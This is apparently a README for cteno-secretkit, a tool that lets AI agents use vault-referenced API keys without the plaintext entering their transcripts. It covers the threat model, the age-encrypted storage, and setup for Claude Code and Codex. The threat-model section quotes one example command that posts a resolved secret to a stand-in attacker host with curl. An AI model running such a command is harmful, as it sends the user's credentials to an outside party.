# cteno-secretkit

**Let an AI agent use your API keys and passwords to get work done — without the
plaintext ever entering its transcript.**

Your agent references a secret as `secret://vault/<id>` and runs the command
through `secret-exec`. The real value is resolved *downstream* of what the agent
records, injected into the command that actually runs, and scrubbed back out of
the output before the agent sees it. The transcript keeps the reference; the
service you called gets the real value; the agent gets the result with the secret
masked.

```
agent writes:   secret-exec run 'curl -H "Authorization: Bearer secret://vault/gh" https://api.github.com/user'
transcript:     …secret://vault/gh…                 (reference, never the value)
github.com got: Authorization: Bearer ghp_realvalue (the real value)
agent sees:     { "login": "me", … }                (result; any echoed secret → ***)
```

Works the same in **Claude Code**, **Codex**, and **Cteno**. No daemon, no cloud,
no account. Each `secret-exec run` resolves and exits.

## Threat model — what this does and does not promise

The guarantee is exactly the one your OS keychain gives:

> **The plaintext never enters the agent transcript / LLM context.**

Explicitly **out of scope** (same as a keychain — if an attacker already has
these, nothing helps):

- A resolved value briefly lives in the child process it is injected into, visible
  to other processes running as the same OS user (`ps`, `/proc`).
- An agent that is *actively trying* to exfiltrate a secret it is allowed to
  resolve can still do so (`secret-exec run 'curl attacker.com -d secret://vault/x'`).
  Output scrubbing is defense-in-depth against *accidental* echo, not a sandbox.
- Your machine being compromised, your network being tapped, etc.

If you need to stop a *malicious* agent from using a secret, don't give it access
to that secret. This tool stops the *ordinary* leak: a helpful agent pasting your
key into a transcript that gets logged, synced, and fed back into a model.

## How the vault works

Secrets are stored **encrypted at rest** with [age](https://age-encryption.org)
via [fnox](https://github.com/) — a single `fnox.toml` holds age-encrypted
ciphertext, one line per secret. The age **identity** (the decryption key) is
never written next to the vault: it is unlocked from a passphrase-wrapped
`identity.age` into memory for the session, and exported to the `fnox` child that
`secret-exec` spawns as `FNOX_AGE_KEY` — never to anything that gets recorded.

Because the vault is just an age-encrypted file, **backup and cross-device sync
are trivial and zero-knowledge**: copy `fnox.toml` (ciphertext) and the
passphrase-wrapped `identity.age` to iCloud / a network drive / a USB stick. On a
new device, restore both and unlock with your passphrase. We host nothing.

## Layout

```
crates/
  secret-core/    pure ref-parsing / substitution / output-scrubbing (no deps)
  secret-exec/    the no-daemon exec wrapper (secret-exec run "<cmd>")
plugins/
  claude-code/    .claude-plugin/plugin.json + skill teaching the agent the rule
  codex/          AGENTS.md snippet + env wiring
```

## Install

### Build

```bash
cargo build --release        # produces target/release/secret-exec
# put it on PATH, e.g.:
install -m755 target/release/secret-exec ~/.local/bin/
```

You also need [`fnox`](https://github.com/) and [`age`](https://age-encryption.org)
on `PATH`.

### Set up a vault

```bash
mkdir -p ~/.config/cteno-secretkit && cd ~/.config/cteno-secretkit
age-keygen -o identity.txt                       # your identity (recipient printed)
# create fnox.toml with:  [providers.local]\n type="age"\n recipients=["age1…"]
FNOX_AGE_KEY_FILE=identity.txt fnox set github-token 'ghp_…' --provider local -c fnox.toml --no-daemon --non-interactive
# then passphrase-wrap the identity for backup and DELETE the raw one:
age -p -o identity.age identity.txt && rm identity.txt
```

### Claude Code

Install the plugin directory (`plugins/claude-code`) as a Claude Code plugin. The
bundled skill teaches the agent to reference `secret://vault/<id>` and wrap
commands in `secret-exec run`. Export the vault env before launching:

```bash
export SECRET_VAULT_DIR="$HOME/.config/cteno-secretkit"
export FNOX_AGE_KEY_FILE="$SECRET_VAULT_DIR/identity.txt"   # from your unlock step
```

### Codex

See [`plugins/codex/README.md`](plugins/codex/README.md).

## License

MIT.
